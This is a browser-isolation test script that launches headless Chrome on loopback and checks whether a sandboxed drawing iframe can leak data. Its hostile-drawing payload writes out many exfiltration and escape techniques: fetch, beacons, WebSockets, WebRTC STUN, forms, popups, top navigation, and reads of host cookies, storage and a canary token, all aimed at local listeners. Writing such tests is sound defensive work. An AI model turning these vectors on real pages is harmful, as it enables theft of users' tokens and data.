// The stage's isolation, proved in a real browser: a hostile drawing in the real stage documents, against listeners that
// count what reaches them. Run: node tests/interactive/isolation_probe.mjs   (from codeboard/). Exit 0: nothing reached
// a listener from the stage, nothing of the host's was read, and each control did reach one, so a zero means blocked.
// Loopback only; it starts one headless Chrome on a throwaway profile and kills only that.
import {execFileSync, spawn} from "node:child_process";
import dgram from "node:dgram";
import {mkdirSync, rmSync} from "node:fs";
import http from "node:http";
import net from "node:net";
import path from "node:path";
import {fileURLToPath} from "node:url";
import {drawingDocument, stageDocument} from "../../src/blocks/interactive/stage.ts";

const CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe";
const HERE = path.dirname(fileURLToPath(import.meta.url));
const CANARY = "CANARY-room-token-7f1c";
// P52-12's planned share-viewer policy: the stage has to come alive under it too.
const VIEWER_CSP = "default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src data:; connect-src 'self'";
const SETTLE_MS = 8000;
const sleep = (ms) => new Promise((done) => setTimeout(done, ms));
const listen = (server) => new Promise((done) => server.listen(0, "127.0.0.1", () => done(server.address().port)));

const hits = [];                                           // everything any listener heard, tagged by who aimed there
const attacker = http.createServer((request, response) => {
  hits.push(request.url);
  response.writeHead(200, {"Access-Control-Allow-Origin": "*", "Content-Type": "text/html"});
  response.end("<p>reached</p>");
});
attacker.on("upgrade", (request, socket) => {
  hits.push(request.url);
  socket.destroy();
});
const A = `127.0.0.1:${await listen(attacker)}`;
const sockets = [], extra = {};
for (const who of ["p", "control"]) {                      // preconnect and STUN carry no path: one port each
  const tcp = net.createServer((socket) => {
    hits.push(`/${who}/preconnect`);
    socket.destroy();
  });
  const udp = dgram.createSocket("udp4");
  udp.on("message", () => hits.push(`/${who}/webrtc`));
  await new Promise((done) => udp.bind(0, "127.0.0.1", done));
  extra[who] = {tcp: await listen(tcp), udp: udp.address().port};
  sockets.push(tcp, udp);
}

// What a hostile drawing tries without leaving its document.
const reads = (who, host) => `
const A = "${A}", at = (name) => "http://" + A + "/${who}/" + name, results = {};
const tell = (more) => top.postMessage({probe: "${who}-reads", ...more}, "*");
const attempt = (name, run) => {
  try { results[name] = "returned " + String(run()); } catch (error) { results[name] = "threw " + error.name; }
};
attempt("origin", () => self.origin);
attempt("parentDocument", () => parent.document.documentElement.outerHTML);
attempt("hostToken", () => top.document.querySelector("meta[name=room-token]").content);
attempt("hostStorage", () => top.localStorage.getItem("room-token"));
attempt("ownStorage", () => localStorage.getItem("room-token"));
attempt("cookie", () => document.cookie);
fetch(at("fetch")).catch(() => {});
fetch("${host}/api/${who}-room", {method: "POST", body: "x", mode: "no-cors"}).catch(() => {});
attempt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", at("xhr")); x.send(); });
attempt("beacon", () => navigator.sendBeacon(at("beacon"), "x"));
attempt("socket", () => new WebSocket("ws://" + A + "/${who}/socket"));
attempt("events", () => new EventSource(at("events")));
attempt("image", () => { new Image().src = at("image"); });
const add = (tag, attributes) => {
  const element = document.createElement(tag);
  for (const [key, value] of Object.entries(attributes)) element.setAttribute(key, value);
  document.body.append(element);
  return element;
};
add("script", {src: at("script")});
add("link", {rel: "stylesheet", href: at("stylesheet")});
add("link", {rel: "prefetch", href: at("prefetch")});
add("link", {rel: "preconnect", href: "http://127.0.0.1:${extra[who].tcp}"});
add("style", {}).textContent = "body{background:url(" + at("css") + ")} @font-face{font-family:z;src:url(" + at("font") + ")} p{font-family:z}";
add("p", {}).textContent = "z";
add("iframe", {src: at("frame")});
add("object", {data: at("object")});
add("video", {src: at("video"), preload: "auto"});
add("iframe", {srcdoc: "<script>fetch('" + at("nested") + "').catch(() => {})<\\/script>"});
attempt("worker", () => new Worker(URL.createObjectURL(new Blob(["fetch('" + at("worker") + "')"]))));
attempt("form", () => { const form = add("form", {action: at("form"), method: "post"}); form.submit(); });
attempt("popup", () => window.open(at("popup")));
attempt("topNavigation", () => { top.location.href = at("top"); });
attempt("parentNavigation", () => { if (parent !== top) parent.location.href = at("parent"); });
attempt("webrtc", () => {
  const peer = new RTCPeerConnection({iceServers: [{urls: "stun:127.0.0.1:${extra[who].udp}"}]});
  peer.createDataChannel("x");
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
});
setTimeout(() => tell({results}), 500);
`;

// Each way of leaving gets a frame to itself, since succeeding or being refused both end the document.
const leaves = (who) => ({
  self: {markup: "", script: `location.href = "http://${A}/${who}/self";`},
  refresh: {markup: `<meta http-equiv="refresh" content="0;url=http://${A}/${who}/refresh">`},
  link: {
    markup: `<a id="go" href="http://${A}/${who}/link" ping="http://${A}/${who}/ping">go</a>`,
    script: `document.getElementById("go").click();`,
  },
  dataUrl: {markup: "", script: `location.href = "data:text/html,<script>fetch('http://${A}/${who}/data-url')</scr" + "ipt>";`},
});

// The player's half, in a drawing behaving itself: the state reaches it, a data-anchor click comes back relayed, a link to
// a fragment of the drawing leaves it alive, and a post past our outer frame does not look like it came from it.
const painted = {
  markup: `<p id="on" data-step="s1 s3">one</p><p id="off" data-step="s2">two</p><a id="go" href="#off" data-anchor="a1">go</a>`,
  script: `addEventListener("message", (event) => setTimeout(() => {
    top.postMessage({probe: "painted", on: [...document.querySelectorAll("[data-current]")].map((e) => e.id),
      theme: document.documentElement.dataset.theme}, "*");
    document.getElementById("go").click();
    top.postMessage({anchor: "past-the-outer-frame"}, "*");
    setTimeout(() => top.postMessage({probe: "alive"}, "*"), 500);
  }, 100));`,
};

function hostPage(host, controls) {
  const frames = [
    {name: "painted", source: stageDocument(painted)},
    {name: "p-reads", source: stageDocument({markup: "", script: reads("p", host)})},
    ...Object.entries(leaves("p")).map(([name, drawing]) => ({name: `p-${name}`, source: stageDocument(drawing)})),
    ...(controls ? [
      // No policy at all: shows each listener can be reached from a script-only frame.
      {name: "control-reads", source: `<body><script>${reads("control", host)}</script></body>`},
      {name: "control-self", source: `<body><script>${leaves("control").self.script}</script></body>`},
      // The author's document with its own policy but no outer frame: shows the outer frame is what stops navigation.
      {name: "control-bare", source: drawingDocument({markup: "", script: `location.href = "http://${A}/control/bare";`})},
    ] : []),
  ];
  return `<!doctype html><html><head><meta charset="utf-8"><meta name="room-token" content="${CANARY}"></head><body><script>
localStorage.setItem("room-token", "${CANARY}");
document.cookie = "room=${CANARY}";
const heard = [], framed = [];
addEventListener("message", (event) => {
  const outer = framed.find((f) => f.element.contentWindow === event.source);
  // Asking a childless cross-origin window for [0] throws: ask its length first.
  const inner = framed.find((f) => f.element.contentWindow.length && f.element.contentWindow[0] === event.source);
  heard.push({data: event.data, from: outer ? outer.name + ":outer" : inner ? inner.name + ":inner" : "unknown"});
});
for (const {name, source} of ${JSON.stringify(frames).replaceAll("<", "\\u003c")}) {
  const element = document.createElement("iframe");
  element.sandbox = "allow-scripts";
  if (name === "painted") element.onload = () => element.contentWindow.postMessage({step: "s1", playing: false, theme: "light", reducedMotion: false}, "*");
  element.srcdoc = source;
  framed.push({name, element});
  document.body.append(element);
}
setTimeout(() => fetch("/report", {method: "POST", body: JSON.stringify({heard, still: location.pathname})}), ${SETTLE_MS - 2000});
</script></body></html>`;
}

async function run(variant) {
  let reported;
  const report = new Promise((done) => (reported = done));
  const hostHits = [];
  const server = http.createServer((request, response) => {
    if (request.url === "/report") {
      let body = "";
      request.on("data", (chunk) => (body += chunk));
      request.on("end", () => {
        response.end();
        reported(JSON.parse(body));
      });
      return;
    }
    if (request.url !== "/") {
      hostHits.push(request.url);
      return response.writeHead(404).end();
    }
    response.writeHead(200, {"Content-Type": "text/html", ...(variant.csp ? {"Content-Security-Policy": variant.csp} : {})});
    response.end(hostPage(host, variant.controls));
  });
  const host = `http://127.0.0.1:${await listen(server)}`;
  const profile = path.resolve(HERE, "../../../_scratch", `stage_probe_${process.pid}_${variant.name}`);
  mkdirSync(profile, {recursive: true});
  hits.length = 0;
  const chrome = spawn(CHROME, ["--headless=new", `--user-data-dir=${profile}`, "--no-first-run", "--no-default-browser-check",
    "--remote-debugging-port=0", `${host}/`], {stdio: "ignore", windowsHide: true});
  try {
    const got = await Promise.race([report, sleep(60_000).then(() => null)]);
    await sleep(2000);
    return {got, hits: [...hits], hostHits};
  } finally {
    try { execFileSync("taskkill", ["/PID", String(chrome.pid), "/T", "/F"], {stdio: "ignore"}); } catch { /* already gone */ }
    server.closeAllConnections();
    server.close();
    await sleep(500);
    try { rmSync(profile, {recursive: true, force: true}); } catch { /* a handle still closing: _scratch is gitignored */ }
  }
}

const failed = [];
const check = (ok, what) => {
  console.log(`${ok ? "ok  " : "FAIL"} ${what}`);
  if (!ok) failed.push(what);
};

for (const variant of [{name: "plain", controls: true}, {name: "viewer", csp: VIEWER_CSP}]) {
  console.log(`\n== host page: ${variant.name}`);
  const {got, hits: all, hostHits} = await run(variant);
  if (!got) {
    check(false, "the host page reported");
    continue;
  }
  const from = (name) => got.heard.filter((one) => one.from.startsWith(`${name}:`));
  const staged = all.filter((url) => url.startsWith("/p/"));
  const wire = (url) => /\/(preconnect|webrtc)$/.test(url);  // no request is made: the page policy has no say over these
  for (const [what, found] of [["no request reached a listener", staged.filter((url) => !wire(url))],
    ["no preconnect or WebRTC packet reached a listener", staged.filter(wire)]]) {
    check(found.length === 0, `stage: ${what} (${[...new Set(found)].join(" ") || "none"}, ${found.length})`);
  }
  const room = hostHits.filter((url) => url.startsWith("/api/p-"));
  check(room.length === 0, `stage: the host's own API heard nothing (${room.join(" ") || "none"})`);
  const reply = from("p-reads").find((one) => one.data.probe === "p-reads");
  console.log("stage reads:", JSON.stringify(reply?.data.results));
  check(!!reply, "stage: the hostile drawing ran to its report");
  check(!JSON.stringify(got.heard).includes(CANARY), "stage: nothing said to the host carries its token");
  check(reply?.data.results.origin === "returned null", "stage: the drawing's origin is opaque");
  for (const name of ["parentDocument", "hostToken", "hostStorage", "ownStorage", "cookie"]) {
    check(!!reply?.data.results[name]?.startsWith("threw"), `stage: ${name} is refused`);
  }
  check(got.still === "/", "stage: the host page was not navigated");
  const paint = from("painted").find((one) => one.data.probe === "painted");
  check(JSON.stringify(paint?.data.on) === '["on"]' && paint?.data.theme === "light", "player: the state reaches the drawing");
  check(from("painted").some((one) => one.from === "painted:outer" && one.data.anchor === "a1"), "bridge: a data-anchor click arrives from the outer frame");
  check(from("painted").some((one) => one.data.probe === "alive"), "player: a fragment link leaves the drawing alive");
  check(got.heard.some((one) => one.data.anchor === "past-the-outer-frame" && one.from === "painted:inner"), "bridge: a post past the outer frame is not from it");
  if (variant.controls) {
    const seen = [...new Set(all.filter((url) => url.startsWith("/control/")))];
    console.log("controls reached:", seen.join(" "), hostHits.filter((url) => url.startsWith("/api/control-")).join(" "));
    for (const name of ["fetch", "image", "self", "bare", "preconnect", "webrtc"]) {
      check(seen.includes(`/control/${name}`), `control: ${name} reaches a listener`);
    }
  }
}

attacker.closeAllConnections();
attacker.close();
for (const socket of sockets) socket.close();
console.log(failed.length ? `\n${failed.length} FAILED` : "\nall passed");
process.exit(failed.length ? 1 : 0);
